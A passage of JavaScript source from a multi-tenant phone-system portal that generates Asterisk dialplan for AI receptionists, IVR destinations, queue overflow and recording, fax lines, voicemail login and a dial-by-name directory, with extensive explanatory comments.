  for (const bot of bots) {
    const options = safeJson(bot.options);
    const fallback = ivrDest(bot.fallback_dest);
    const unresolved = ivrDest(bot.unresolved_dest);

    L.push(
      '',
      `[ai-${bot.id}]`,
      `; ${sanitize(bot.name)} -- reached from tenant-${tenant.id} on ${sanitize(bot.number)}`,
      `; the agent transfers to one of the option names below; nothing else exists here`,
      'exten => s,1,NoOp(AI receptionist ' + sanitize(bot.name) + ')',
      ' same => n,Answer()',
      // A moment before the agent starts speaking, for the same reason a menu
      // waits before its greeting: the first syllable is otherwise clipped on
      // a call that has only just been answered.
      ' same => n,Wait(1)',
    );

    if (!ai.configured) {
      // Not an error in the file -- the receptionist is configured and the
      // platform is not, which is a deployment state and not a broken row.
      // Callers go straight to the fallback, and the log says why rather than
      // leaving somebody to work out that a perfectly good row does nothing.
      L.push(
        ` same => n,NoOp(WARNING no speech agent configured: ${sanitize(ai.problem)})`,
        ...(fallback
          ? destinationLines(tenant, fallback, `receptionist ${sanitize(bot.number)} fallback`)
          : [
              ' same => n,Playback(ss-noservice)',
              ' same => n,Hangup()',
            ]),
        '',
      );
    } else if (!agentDialTarget(bot, ai).dial) {
      // The platform is configured and this receptionist is not reachable
      // on it -- on Telnyx, an agent whose address was never arranged. Same
      // treatment as no provider: callers go to the fallback, the file says
      // why, and the sync's own words are on the row.
      L.push(
        ` same => n,NoOp(WARNING receptionist unreachable: ${sanitize(agentDialTarget(bot, ai).problem)})`,
        ...(fallback
          ? destinationLines(tenant, fallback, `receptionist ${sanitize(bot.number)} fallback`)
          : [' same => n,Playback(ss-noservice)', ' same => n,Hangup()']),
        '',
      );
    } else {
      L.push(
        // Which receptionist this is, on the channel, so the agent leg and
        // the CDR can both be traced back to a row.
        ` same => n,Set(__AI_RECEPTIONIST=${bot.id})`,
        // And which call, so that the leg and the call's record are known for
        // one conversation when it is charged for (ai-usage.js).
        ' same => n,Set(__AI_CALL=${UNIQUEID})',
        // Where the agent's transfer is resolved. A REFER arrives on the
        // *agent's* leg, and Asterisk looks its target up in that channel's
        // TRANSFER_CONTEXT, else in the agent endpoint's own context -- which
        // is the do-nothing one. Inherited onto the agent leg with the double
        // underscore, so `sales` is found here and nowhere else. Without this
        // line the whole confinement was a context nothing consulted.
        ` same => n,Set(__TRANSFER_CONTEXT=ai-${bot.id})`,
        // The options' keys, live while the caller talks to the agent. A key
        // pressed in a call is not something the dialplan can read -- the
        // channel is in Dial's bridge, not waiting for an extension -- so each
        // key is a call feature (features.conf [applicationmap], see
        // aiKeyFeatures) that moves the caller to its option and ends the
        // agent's leg. Single underscore: the caller's keys alone, never a
        // digit the agent sends.
        ...(aiKeyFeatures(bot).length
          ? [` same => n,Set(DYNAMIC_FEATURES=${aiKeyFeatures(bot).map((k) => k.name).join('#')})`]
          : []),
        // No t and no T. Those are the DTMF transfer features, and neither
        // party gets them: the agent transfers by SIP REFER, which is
        // allow_transfer on its endpoint and nothing to do with Dial options,
        // and a caller able to transfer from inside a receptionist context
        // could move themselves onto the account's trunk -- toll fraud with
        // extra steps. b() runs on the agent leg before it is sent and puts
        // the caller's identity in headers the agent can read.
        ` same => n,Dial(${agentDialTarget(bot, ai).dial},${Number(bot.max_seconds || 300)},b(ai-headers-${tenant.id}^s^1))`,
        // Reached only when the agent leg ended without transferring. Which
        // of the two reasons it was decides where the caller goes, and they
        // are genuinely different: an agent that answered and finished had a
        // conversation, and anything else is an outage nobody has noticed.
        //
        // ANSWER alone, deliberately. BUSY, CONGESTION, CHANUNAVAIL and
        // NOANSWER all mean the caller never spoke to anything, so they take
        // the outage path -- treating BUSY as "the conversation ended" would
        // send somebody who heard silence to wherever an unhelpful chat ends,
        // which on most accounts is a mailbox rather than a person.
        ' same => n,GotoIf($["${DIALSTATUS}"="ANSWER"]?unresolved,1)',
        ` same => n,NoOp(agent unreachable -- DIALSTATUS=\${DIALSTATUS})`,
        ' same => n,Goto(fallback,1)',
        '',
      );
    }

    for (const opt of options) {
      const slug = intentSlug(opt.intent);
      if (!slug) {
        L.push(
          `; option "${sanitize(String(opt.intent ?? ''))}" is not a usable transfer target and was skipped`,
          '',
        );
        continue;
      }
      const where = `receptionist ${sanitize(bot.number)} option ${slug}`;
      L.push(
        `exten => ${slug},1,NoOp(${sanitize(opt.label || slug)})`,
        ...destinationLines(tenant, opt, where),
        '',
      );
      // The way out for somebody who has stopped talking to the robot. Same
      // destination, reached by pressing a key -- which is what a person does
      // the moment they decide it is not helping, and a receptionist with no
      // keypad answer at all is the thing everybody hates about these.
      //
      // Not `exten => 2,1,Goto(...)`, which is what this was: an extension is
      // only dialled while the dialplan waits for one, and during the
      // conversation the caller is in Dial's bridge, so the key went to the
      // agent instead -- which had not been told what it meant. The key is a
      // call feature now (aiKeyFeatures), named here for whoever reads this.
      const key = aiKeyFeatures(bot).find((k) => k.slug === slug);
      if (key) L.push(`; key ${key.digit} -> ${slug}: call feature ${key.name} (features.conf)`, '');
    }

    for (const [ext, what, dest] of [
      ['unresolved', 'the agent finished without routing the call', unresolved],
      ['fallback', 'the agent could not be reached', fallback],
    ]) {
      L.push(
        `exten => ${ext},1,NoOp(${what})`,
        ...(dest
          ? destinationLines(tenant, dest, `receptionist ${sanitize(bot.number)} ${ext}`)
          : [' same => n,Playback(vm-goodbye)', ' same => n,Hangup()']),
        '',
      );
    }

    // Anything else the agent might transfer to. Named explicitly rather than
    // left to fall off the end of the context, because falling off the end
    // hangs up on a caller who is still holding the phone -- and because a
    // model that invented a target should produce a log line saying so.
    //
    // `_[a-z]!` rather than a class listing every character an intent can
    // contain: a trailing `-` inside an Asterisk pattern class is ambiguous,
    // and a pattern the parser rejects takes the whole context down -- every
    // option on this receptionist with it. One lowercase letter followed by
    // anything is unambiguous, and intentSlug guarantees every real target
    // starts with one. Literal extensions still win over a pattern, so this
    // catches only what is not an option.
    L.push(
      'exten => _[a-z]!,1,NoOp(WARNING the agent transferred to ${EXTEN}, which is not an option here)',
      ' same => n,Goto(unresolved,1)',
      '',
    );
  }

  // What the agent is told about the caller, as SIP headers on its leg.
  // Telnyx maps X-Foo-Bar to the dynamic variable {{foo_bar}}, so a greeting
  // may say the caller's name and the instructions may act on their number;
  // other providers ignore what they do not read. Run as a pre-dial handler
  // on the agent leg, which is the only place a header can be put on the
  // INVITE that leg is about to send.
  if (ai.configured) {
    L.push(
      '',
      `[ai-headers-${tenant.id}]`,
      '; on the agent leg, before it is sent -- who is calling, for the agent to read',
      'exten => s,1,Set(PJSIP_HEADER(add,X-Caller-Number)=${CALLERID(num)})',
      ` same => n,Set(PJSIP_HEADER(add,X-Caller-Name)=${keep('caller', '${CALLERID(name)}')})`,
      ` same => n,Set(PJSIP_HEADER(add,X-Account-Name)=${sanitize(tenant.name)})`,
      // And when this leg ends, how long it was answered for.
      ` same => n,Set(CHANNEL(hangup_handler_push)=ai-done-${tenant.id},s,1)`,
      ' same => n,Return()',
      ...legEndLines(tenant.id),
    );
  }

  return L;
}

/** The timeout/invalid destination on an IVR row, which is a JSON object or nothing. */
function ivrDest(text) {
  try {
    const parsed = storedJson(text || 'null');
    return parsed && typeof parsed === 'object' && parsed.dest_type ? parsed : null;
  } catch {
    return null;
  }
}

/**
 * The dialplan for "and then what?", for every kind of destination there is.
 *
 * An IVR option used to be able to reach an extension, a ring group or a
 * queue, because those are the three things that are a number in the tenant
 * context and a Goto was the whole implementation. A mailbox, the company
 * directory, another menu and an outside number all needed something else, so
 * none of them could be chosen -- "press 2 to leave a message" was not a thing
 * the product could express.
 *
 * `where` names the option in the warning a broken destination generates, so
 * whoever reads the console knows which digit on which menu is dead rather
 * than that something, somewhere, points at nothing.
 */
function destinationLines(tenant, dest, where) {
  const type = dest?.dest_type;
  const bad = (why) => [
    ` same => n,NoOp(WARNING ${where} ${why})`,
    // A caller who reaches this hears an answer rather than silence and a
    // dropped call. The option is broken either way; being told is better.
    ' same => n,Playback(ss-noservice)',
    ' same => n,Hangup()',
  ];

  if (type === 'hangup') {
    return [' same => n,Playback(vm-goodbye)', ' same => n,Hangup()'];
  }

  if (type === 'directory') {
    return [` same => n,Goto(tenant-${tenant.id},directory,1)`];
  }

  if (type === 'external') {
    const digits = externalDigits(dest.dest_value);
    // Never interpolated raw. This is the one destination that leaves the
    // platform, and the value reaches a generated config file.
    if (!digits) return bad('has an outside number that is not dialable');

    // The number the account presents, set before the call leaves.
    //
    // The normal outbound path picks this up from cid-<tenant>, which is keyed
    // by the extension placing the call -- and a menu transfer has no
    // extension. Without this the leg out keeps the caller ID of the person
    // who rang in, so the account would be presenting a stranger's number:
    // spoofing, in the sense carriers now check for, and the leg is dropped or
    // marked untrusted rather than delivered.
    const presented = presentedBy(null, tenant);
    return [
      ` same => n,NoOp(Transferring to outside number ${digits})`,
      ...(presented.e164
        ? [` same => n,Set(CALLERID(num)=${presented.e164})`]
        : [
            ` same => n,NoOp(WARNING ${where} dials out and this account presents no number of its own)`,
          ]),
      // Through the account's own outbound context, so the call goes out on
      // their trunk, is rated against the wholesale deck and counts against
      // their channel cap. Dialling the trunk from here would be a call
      // nothing bills and nothing counts.
      ` same => n,Goto(outbound-tenant-${tenant.id},${digits},1)`,
    ];
  }

  if (type === 'voicemail') {
    const box = db
      .prepare(`SELECT * FROM voicemail_boxes WHERE id = ? AND tenant_id = ? AND status = 'active'`)
      .get(Number(dest.dest_id), tenant.id);
    if (!box) return bad('points at a mailbox that is not on this account');
    return [
      ' same => n,Answer()',
      // `u` is the unavailable greeting -- what the mailbox owner recorded for
      // exactly this, somebody who rang and did not reach them.
      ` same => n,VoiceMail(${box.mailbox}@tenant-${tenant.id},u)`,
      ' same => n,Hangup()',
    ];
  }

  const number = destinationNumber(tenant.id, type, dest?.dest_id);
  if (!number) return bad(`points at a ${sanitize(type || 'destination')} that is not on this account`);
  return [` same => n,Goto(tenant-${tenant.id},${number},1)`];
}

function safeJson(text) {
  try {
    const parsed = storedJson(text || '[]');
    return Array.isArray(parsed) ? parsed : [];
  } catch {
    return [];
  }
}

/**
 * Where a queue sends a caller it could not answer.
 *
 * app_queue hands the call back to the dialplan with QUEUESTATUS set --
 * TIMEOUT, FULL, JOINEMPTY, LEAVEEMPTY. Every one of those is a caller who
 * waited and got nothing, so the one outcome worth avoiding is dropping them
 * silently, which is what happens with no lines after Queue().
 */
function queueOverflow(tenant, queue) {
  if (queue.overflow_type === 'hangup') {
    return [' same => n,Playback(vm-goodbye)', ' same => n,Hangup()'];
  }
  if (!queue.overflow_id) {
    return [
      ` same => n,NoOp(WARNING no overflow set for queue ${queue.number} -- caller is being dropped)`,
      ' same => n,Playback(vm-goodbye)',
      ' same => n,Hangup()',
    ];
  }

  if (queue.overflow_type === 'voicemail') {
    const box = db
      .prepare(`SELECT * FROM voicemail_boxes WHERE id = ? AND tenant_id = ? AND status = 'active'`)
      .get(queue.overflow_id, tenant.id);
    if (!box) {
      return [
        ` same => n,NoOp(WARNING queue ${queue.number} overflows to a mailbox that no longer exists)`,
        ' same => n,Hangup()',
      ];
    }
    return [` same => n,VoiceMail(${box.mailbox}@tenant-${tenant.id},u)`, ' same => n,Hangup()'];
  }

  // Extension, ring group or another queue -- all of them are a number in
  // this tenant's own context.
  const table = { extension: 'extensions', ring_group: 'ring_groups', queue: 'queues' }[queue.overflow_type];
  const row = table
    ? db.prepare(`SELECT number FROM ${table} WHERE id = ? AND tenant_id = ?`).get(queue.overflow_id, tenant.id)
    : null;
  if (!row) {
    // Told, not dropped. The caller has just waited out a queue; being hung
    // up on in silence reads as a fault in their phone, and the fault is in
    // the portal -- a destination deleted after it was chosen.
    return [
      ` same => n,NoOp(WARNING queue ${queue.number} overflows to a ${queue.overflow_type} that no longer exists)`,
      ' same => n,Playback(ss-noservice)',
      ' same => n,Hangup()',
    ];
  }
  return [` same => n,Goto(tenant-${tenant.id},${row.number},1)`];
}

/** What tells two files made in the same second apart: the last twelve characters of the call's id. */
const CALL_TAIL = `${keep('file', '${UNIQUEID}').slice(0, -1)}:-12}`;

/**
 * Recording a queue call, which nothing else in the dialplan can do for it.
 *
 * A queue call never traverses the agent's extension block -- app_queue rings
 * the member interface directly -- so the per-extension policy and the
 * rec-<tenant> context both miss it entirely. Everything a queue call needs is
 * set here, on the caller's channel, before it joins.
 *
 * Automatic recording itself is switched on by monitor_type in the ast_queues
 * realtime view, not from here. What is missing without this is the *name*:
 * left alone, app_queue writes into the monitor spool under a name of its own
 * invention, where the portal never finds it -- so the recording exists, is
 * indexed nowhere, expires never, and is visible to no one entitled to it.
 * MONITOR_FILENAME puts it in our tree, and the CDR user field carries the
 * path back the same way an extension recording's does.
 */
function queueRecording(tenant, queue, settings, touch) {
  const root = storageRoot();
  const dir = `${root}/\${STRFTIME(\${EPOCH},UTC,%Y/%m)}/tenant-${tenant.id}`;

  if (queue.record_calls) {
    // Named for the queue rather than an agent: which agent takes the call is
    // not known yet. The row is attributed to whoever answered when the CDR
    // is indexed, from the channel.
    const base =
      `\${STRFTIME(\${EPOCH},UTC,%Y-%m-%dT%H-%M-%S)}_q${queue.number}_inbound_` +
      CALL_TAIL;
    return [
      ` same => n,Set(QREC_REL=\${STRFTIME(\${EPOCH},UTC,%Y/%m)}/tenant-${tenant.id}/${base})`,
      ...ensureDir(dir),
      // No extension: app_queue appends monitor_format to it.
      ` same => n,Set(MONITOR_FILENAME=${root}/\${QREC_REL})`,
      ' same => n,Set(CDR(userfield)=rec:${QREC_REL}.wav)',
      ...touchClear(),
    ];
  }

  if (!touch) return touchClear();
  // The agent is the called party on a queue call, always -- hence x, fixed,
  // rather than the inbound/outbound test an extension needs.
  return touchSetup(tenant, settings, `q${queue.number}`, { direction: 'inbound', option: 'x' });
}

/**
 * A DID that answers into a mailbox rather than ringing anything. The
 * destination is the mailbox row; a number pointed at a mailbox that has
 * since been deleted says so rather than dropping the caller silently.
 */
/**
 * The dialable number of a routing destination, from its row id.
 *
 * Everywhere the portal stores "where does this go", it stores a *row id*:
 * `dids.destination_id`, an IVR option's `dest_id`, a ring group's
 * `fallback_id`. That is what the routing screens write and what the delete
 * paths compare against.
 *
 * Three of the four places that turned one into a dialplan Goto put the row
 * id in as though it were an extension number. A DID pointed at extension
 * 1001 generated `Goto(tenant-1,4,1)`, Asterisk answered "sent to invalid
 * extension" and hung up on the caller -- while the portal showed the number
 * as routed. Inbound calling, the most important path in the product, was
 * broken for every account on every install.
 *
 * One resolver now, used by all of them, so a fourth caller cannot get it
 * wrong in a new way.
 */
const DESTINATION_TABLES = {
  extension: 'extensions',
  ring_group: 'ring_groups',
  queue: 'queues',
  ivr: 'ivrs',
  // A receptionist answers on a number in the tenant context like everything
  // else here, so a DID, a menu option and a queue overflow all reach one the
  // same way -- by dialling its number -- and none of them needs to know that
  // what answers is an agent rather than a menu.
  ai_receptionist: 'ai_receptionists',
  // A conference room answers on its own number too (renderConferences).
  conference: 'conference_rooms',
};

function destinationNumber(tenantId, type, id) {
  const table = DESTINATION_TABLES[type];
  if (!table || !id) return null;
  let row;
  try {
    row = db.prepare(`SELECT number FROM ${table} WHERE id = ? AND tenant_id = ?`).get(Number(id), Number(tenantId));
  } catch (err) {
    if (/no such table/.test(err.message)) return null;
    throw err;
  }
  return row?.number ?? null;
}

/** Where an inbound number hands the call off inside the tenant context. */
function didGoto(tenant, did) {
  const number = destinationNumber(tenant.id, did.destination_type, did.destination_id);
  if (!number) {
    // Said out loud rather than silently generating a Goto to nowhere. A
    // caller reaching this hears the not-in-service prompt, which is at least
    // an answer.
    return (
      ` same => n,NoOp(WARNING ${did.e164} points at a ${sanitize(did.destination_type)} that is not on this account)\n` +
      ' same => n,Playback(ss-noservice)'
    );
  }
  return ` same => n,Goto(tenant-${tenant.id},${number},1)`;
}

// `dialled` is the number a caller pressed to get here -- a DID or an
// extension -- and appears only in the warning, so whoever reads the log
// knows which number is broken.
//
// Or what they reached instead: a parking lot passes its name, and a name is
// whatever the account typed. Sanitized here rather than by each caller, so
// that a lot called "Exec (Lobby)" whose mailbox has gone is a warning in the
// log, not a line the tripwire (lib/config-tripwire.js) reads as Exec() and
// refuses the account's whole dialplan for.
function didVoicemail(tenant, boxId, dialled) {
  const box = db
    .prepare(`SELECT * FROM voicemail_boxes WHERE id = ? AND tenant_id = ? AND status = 'active'`)
    .get(boxId, tenant.id);
  if (!box) return ` same => n,NoOp(WARNING ${sanitize(dialled)} points at a mailbox that no longer exists)`;
  return ` same => n,Answer()\n same => n,VoiceMail(${box.mailbox}@tenant-${tenant.id},u)`;
}

/**
 * A DID that answers into a fax line.
 *
 * Two shapes behind it, and they need opposite things from the dialplan:
 *
 *   ata -- there is a fax machine on an adapter. The switch gets out of the
 *          way and passes the call to the device. T.38 negotiation happens
 *          between the endpoints; all this has to do is not transcode.
 *
 *   web -- there is no hardware, so the switch is the fax machine.
 *          ReceiveFax answers, spends a minute demodulating, and drops a TIFF
 *          where the portal can pick it up and email it.
 *
 * Answering is not optional for the web case: a fax sender waits for CED and
 * gives up without it, so a fax line that rings is a fax line that never
 * receives anything.
 */
function didFax(tenant, lineId, dialled) {
  const line = db
    .prepare(`SELECT * FROM fax_lines WHERE id = ? AND tenant_id = ? AND status = 'active'`)
    .get(lineId, tenant.id);
  if (!line) return ` same => n,NoOp(WARNING ${dialled} points at a fax line that no longer exists)`;

  if (line.mode === 'ata') {
    const ext = line.extension_id
      ? db.prepare('SELECT number FROM extensions WHERE id = ?').get(line.extension_id)
      : null;
    if (!ext) return ` same => n,NoOp(WARNING fax line ${sanitize(line.name)} has no extension to ring)`;
    // Straight to the line, and deliberately no Answer() first: answering
    // here would put the switch in the middle of a T.38 negotiation it has no
    // part in.
    return ` same => n,Goto(tenant-${tenant.id},${ext.number},1)`;
  }

  if (!line.deliver_to) {
    // Receiving a fax and having nowhere to put it wastes a minute of the
    // sender's time and produces nothing, which is worse than not answering.
    return ` same => n,NoOp(WARNING fax line ${sanitize(line.name)} has nowhere to deliver -- not answering)\n same => n,Hangup()`;
  }

  const dir = `${faxRoot()}/tenant-${tenant.id}`;
  const file = `${dir}/\${STRFTIME(\${EPOCH},UTC,%Y-%m-%dT%H-%M-%S)}_${line.id}_${CALL_TAIL}.tif`;
  return [
    ' same => n,Answer()',
    // Give the sending machine a moment before ReceiveFax starts listening;
    // without it the first tones are missed often enough to matter.
    ' same => n,Wait(1)',
    ` same => n,Set(FAXOPT(ecm)=yes)`,
    ` same => n,Set(FAXOPT(headerinfo)=${sanitize(line.header || tenant.name)})`,
    ` same => n,Set(FAXOPT(localstationid)=${sanitize(dialled)})`,
    ...ensureDir(dir),
    ` same => n,Set(FAX_FILE=${file})`,
    // Carried on the CDR the same way a recording's path is, so the portal
    // can find what was received without reconstructing the filename.
    ' same => n,Set(CDR(userfield)=fax:${FAX_FILE})',
    ' same => n,ReceiveFax(${FAX_FILE})',
  ].join('\n');
}

/**
 * An extension that lands on something other than a person's handsets.
 *
 * Returns null for the ordinary case -- 'user' -- so the caller falls through
 * to the device dialling below and nothing about an existing line changes
 * shape. Everything else terminates the extension's block here.
 *
 * A ring group, queue or menu is reached by Goto rather than by repeating its
 * dialplan: those numbers are already rendered in this context, one of them
 * is the definition, and generating a second copy is how the two drift.
 */
function assignedTarget(tenant, ext) {
  const type = ext.assigned_type ?? 'user';
  if (type === 'user') return null;

  if (type === 'unassigned') {
    // Deliberately not silence. A number that answers and says "not in
    // service" is a number somebody has not finished setting up; a number
    // that does nothing is indistinguishable from a broken switch.
    return [
      ` same => n,NoOp(${ext.number} is not assigned to anything yet)`,
      ' same => n,Playback(ss-noservice)',
    ];
  }

  if (type === 'external') {
    if (!ext.assigned_value) {
      return [` same => n,NoOp(WARNING ${ext.number} forwards outside but has no number set)`];
    }
    // While the account's calls outside are stopped this line would tell
    // somebody ringing in that their call cannot be completed, on an account
    // whose people were told that callers still get through. It has no phone of
    // its own to ring, so the caller can leave a message, where it has a mailbox.
    if (sendingOnStopped(tenant, toE164(ext.assigned_value))) {
      const box = db
        .prepare(`SELECT * FROM voicemail_boxes WHERE extension_id = ? AND tenant_id = ? AND status = 'active'`)
        .get(ext.id, tenant.id);
      if (box) {
        return [
          ` same => n,NoOp(${ext.number} is an outside number, and calls outside are stopped on this account)`,
          didVoicemail(tenant, box.id, ext.number),
        ];
      }
    }
    // Out through [outbound] like any other outside call, so it picks up the
    // account's trunk, its caller id and its recording the same way -- an
    // internal number that reaches a mobile is still a call the account
    // placed.
    return [
      ' same => n,Set(__CALL_DIRECTION=outbound)',
      // The same fact, recorded where the CDR can carry it. CALL_DIRECTION is
      // a channel variable and channel variables do not reach cdr_manager --
      // only CDR variables do, via the [mappings] section of
      // cdr_manager.conf. Without this the portal guessed direction from how
      // many digits were dialled, so an inbound call to extension 1001 was
      // filed as an internal one.
      ' same => n,Set(CDR(direction)=outbound)',
      // Through [outbound], not at a PJSIP endpoint called "outbound" -- there
      // is no such endpoint, and this line dialled one for as long as it has
      // existed. Goto gets the account's own trunk, its number format and its
      // recording options, which is what the note above always claimed.
      ` same => n,Goto(outbound,${toE164(ext.assigned_value)},1)`,
    ];
  }

  if (type === 'voicemail') return [didVoicemail(tenant, ext.assigned_id, ext.number)];
  if (type === 'fax') return [didFax(tenant, ext.assigned_id, ext.number)];

  const table = { ring_group: 'ring_groups', queue: 'queues', ivr: 'ivrs' }[type];
  if (!table) return [` same => n,NoOp(WARNING ${ext.number} has an unknown assignment: ${sanitize(type)})`];
  const row = ext.assigned_id
    ? db
        .prepare(`SELECT number FROM ${table} WHERE id = ? AND tenant_id = ?`)
        .get(ext.assigned_id, tenant.id)
    : null;
  if (!row) {
    return [
      ` same => n,NoOp(WARNING ${ext.number} points at a ${type.replace('_', ' ')} that no longer exists)`,
      ' same => n,Playback(ss-noservice)',
    ];
  }
  return [` same => n,Goto(tenant-${tenant.id},${row.number},1)`];
}

/**
 * Retrieval. *97 checks your own mailbox from your own handset; *98 asks
 * which mailbox, for a shared phone or somebody covering a colleague.
 *
 * Emitted inside the tenant context, so a mailbox number is only ever
 * resolved within the account that dialled.
 */
/**
 * Logging in to a mailbox from a telephone, for every way in: *97, *98, *98
 * with the number after it, and `*` at a greeting or a menu. They all end up in
 * one context, [vm-login-<account>], because the wrong PINs are counted there:
 * see services/mailbox-lock.js.
 *
 * app_voicemail's own login prompt is "Comedian Mail. Mailbox?" -- the name
 * of a 1990s product, spoken to every customer of this platform who dials
 * *98 or presses * at a greeting. There is no setting to change it: the
 * prompt is a sound file the application names itself. So: play a prompt of
 * this platform's choosing and read the mailbox number here, let
 * VMAuthenticate ask for that mailbox's PIN, and open it with VoiceMailMain's
 * `s` -- which skips the PIN there and only there, because it was asked for a
 * moment ago. Everywhere else `s` stays forbidden: with a mailbox pre-filled
 * and no authentication before it, `s` is a door into somebody's messages.
 *
 * The prompt is the operator's own recording when there is one --
 * custom/vm-welcome under the switch's sounds directory, recorded however
 * they like ("Welcome to Cloud Pathway voicemail") -- and otherwise stock
 * prompts that say the same thing plainly: "please enter your extension, then
 * press pound", where the switch has all three. "Please enter your" is one of
 * Asterisk's *extra* sounds; without them it is "extension, then press pound".
 * Looked for at render time, so recording one and re-applying the
 * configuration is all it takes to use it.
 */
const renderMailboxLogin = askWhichMailbox;

/** The operator's own welcome, or the stock words. */
export const STOCK_LOGIN_PROMPT = 'vm-extension&vm-then-pound';
export const EXTRA_LOGIN_PROMPT = 'please-enter-your&vm-extension&vm-then-pound';
export const CUSTOM_LOGIN_PROMPT = 'custom/vm-welcome';

export function mailboxLoginPrompt() {
  const root = process.env.ASTERISK_SOUNDS_DIR || '/var/lib/asterisk/sounds';
  // Where Playback looks: the language folder first, then the root. Any
  // format Asterisk can play counts, since it picks the best one itself.
  const dirs = [path.join(root, 'custom'), path.join(root, 'en', 'custom')];
  for (const dir of dirs) {
    try {
      if (fs.readdirSync(dir).some((f) => /^vm-welcome\.(wav|gsm|ulaw|alaw|sln|sln16|g722|wav49)$/i.test(f))) {
        return CUSTOM_LOGIN_PROMPT;
      }
    } catch {
      // No such folder, or not readable from here: the stock prompt.
    }
  }
  return soundRecorded('please-enter-your', [path.join(root, 'en'), root]) ? EXTRA_LOGIN_PROMPT : STOCK_LOGIN_PROMPT;
}

/** Whether any of these folders of the switch's holds this recording, in any format it plays. */
function soundRecorded(name, dirs) {
  return dirs.some((dir) => {
    try {
      return fs.readdirSync(dir).some((f) => f.startsWith(`${name}.`) && /\.(wav|gsm|ulaw|alaw|sln|sln16|g722|wav49)$/i.test(f));
    } catch {
      return false; // No such folder, or not readable from here.
    }
  });
}

/**
 * What a caller on a restricted account hears when they dial out.
 *
 * The operator's own recording when there is one -- custom/calling-restricted
 * under the switch's sounds directory, saying whatever they want said ("Outgoing
 * calls on this account are on hold. Please contact billing. You can still
 * call 911.") -- found at render time like the voicemail welcome above.
 * Otherwise "your call cannot be completed because of a temporary error",
 * which is true and does not send the caller to check a number they dialled
 * correctly -- where that recording is installed. It is in Asterisk's *extra*
 * sounds and not the core ones, so on a switch with only the core set this
 * used to name a file that was not there, and a restricted caller was hung up
 * on in silence. Without it, the core set's "cannot be completed as dialed".
 */
export const EXTRA_RESTRICTED_PROMPT = 'cannot-complete-temp-error';
export const STOCK_RESTRICTED_PROMPT = 'cannot-complete-as-dialed';
export const CUSTOM_RESTRICTED_PROMPT = 'custom/calling-restricted';

export const restrictedPrompt = () => refusalPrompt(CUSTOM_RESTRICTED_PROMPT);

/**
 * The same on an account stopped for its day's calling, with a recording of
 * its own (custom/calling-stopped): the one for an unpaid bill says to ring
 * the billing office.
 */
export const stoppedPrompt = () => refusalPrompt('custom/calling-stopped');

function refusalPrompt(custom) {
  const root = process.env.ASTERISK_SOUNDS_DIR || '/var/lib/asterisk/sounds';
  if (soundRecorded(path.basename(custom), [path.join(root, 'custom'), path.join(root, 'en', 'custom')])) return custom;
  if (soundRecorded(EXTRA_RESTRICTED_PROMPT, [path.join(root, 'en'), root])) return EXTRA_RESTRICTED_PROMPT;
  return STOCK_RESTRICTED_PROMPT;
}

function renderVoicemailAccess(tenant) {
  return [
    '; ---- voicemail retrieval',
    'exten => *97,1,NoOp(Voicemail for ${CALLERID(num)})',
    ' same => n,Answer()',
    // No mailbox prompt: the handset already says who it is. The PIN is
    // still asked for -- a phone left on a desk is not proof of identity, and
    // the messages are the private part. Wrong ones are counted apart from
    // everybody else's, so a stranger guessing at this mailbox from outside
    // cannot lock the person out of it here.
    ...askForPin(tenant, '${CALLERID(num)}', 'own'),
    '',
    'exten => *98,1,NoOp(Voicemail -- any mailbox)',
    ' same => n,Answer()',
    ...renderMailboxLogin(tenant),
    '',
    // *98 with the mailbox already on the end, for a key that watches a
    // colleague's mailbox: the phone sends *981002 and lands in 1002 without
    // anybody keying a number they would have to be told.
    //
    // The PIN is still asked for, and that is the whole of the access control
    // here: without it every one of these keys would be a button that reads
    // somebody else's messages, which on a medical account is a disclosure.
    // So the mailbox is pre-filled and the PIN is not, deliberately.
    `exten => _${FEATURE_CODES.voicemail_any}X.,1,NoOp(Voicemail -- mailbox \${EXTEN:${FEATURE_CODES.voicemail_any.length}})`,
    ' same => n,Answer()',
    ...askForPin(tenant, `\${EXTEN:${FEATURE_CODES.voicemail_any.length}}`, 'phone'),
    '',
    ...renderDirectory(tenant),
  ];
}

/**
 * Dial by name: the caller spells a surname and is put through.
 *
 * app_directory reads the same mailbox contexts app_voicemail does, so the
 * list is every mailbox on the account and it cannot drift from the phone
 * system -- somebody who joins is in the directory the moment they have a
 * mailbox, and somebody who leaves is out of it the moment they do not.
 *
 * Two flags are load-bearing:
 *
 *   f  match on first name as well as last. Stock Asterisk asks for the last
 *      name only, and a caller who has been told "Dana in accounts" and does
 *      not know a surname is stuck with an option nobody explains.
 *   e  read the extension number out. It is what a caller writes down so they
 *      can ring straight through next time, and without it the directory is
 *      a one-time transfer rather than something anybody learns from.
 *
 * A name recording (`greet.wav`) is what the caller hears when a match is
 * found. Without one Asterisk spells the name out letter by letter, which is
 * correct, slow, and the reason recording a name is offered in the portal.
 *
 * Reachable as a feature code and as a routing destination, because the two
 * uses are different: *411 is for somebody already inside the company, and an
 * IVR option is for the outside caller the directory actually exists for.
 */
function renderDirectory(tenant) {
  return [
    '; ---- dial by name',
    'exten => *411,1,NoOp(Company directory)',
    ' same => n,Answer()',
    ' same => n,Wait(1)',
    ` same => n,Directory(tenant-${tenant.id},tenant-${tenant.id},fe)`,
    // Directory() returns here when the caller gives up or matches nothing.
    // Falling off the end would hang up on them without a word.
    ' same => n,Playback(vm-goodbye)',
    ' same => n,Hangup()',
    '',
    // The same thing under a name, so an IVR or a DID can point at it the way
    // it points at anything else -- see DESTINATION_TABLES.
    `exten => directory,1,Goto(*411,1)`,
    '',
  ];
}

/**
 * Outbound caller ID, compiled per extension into its own context.
 *
 * Entered as `Gosub(cid-<tenant>,<extension>,1)` from the outbound patterns,
 * just before the call leaves for the trunk. Compiled in rather than resolved
 * at call time, for the same reason the recording policy is: which number a
 * line presents is known when the config is generated, and a dialplan that
 * read it from a database mid-call would be a second place for the rule to
 * live.
 *
 * The number is re-checked against the account's own inventory as this is
 * generated -- see presentedBy() in services/caller-id.js. A line configured
 * with a number that has since been moved to another customer falls back to
 * the account default rather than carrying on presenting somebody else's
 * number, which is both the lawful answer (47 U.S.C. s.227(e)) and what keeps
 * the call's STIR/SHAKEN attestation intact.
 *
 * Only CALLERID is set here, and that is deliberate. Two things it might look
 * like it should also do, and why it does not:
 *
 *   *P-Asserted-Identity* is not added as a header. Setting PJSIP_HEADER on
 *   the calling channel adds headers to that channel's own messages, not to
 *   the INVITE of the leg Dial() is about to create -- so a line here would
 *   look right and do nothing. PAI on the trunk comes from `send_pai=yes` on
 *   the trunk endpoint, which makes Asterisk build it from the caller ID
 *   below. See docs/asterisk-integration.md.
 *
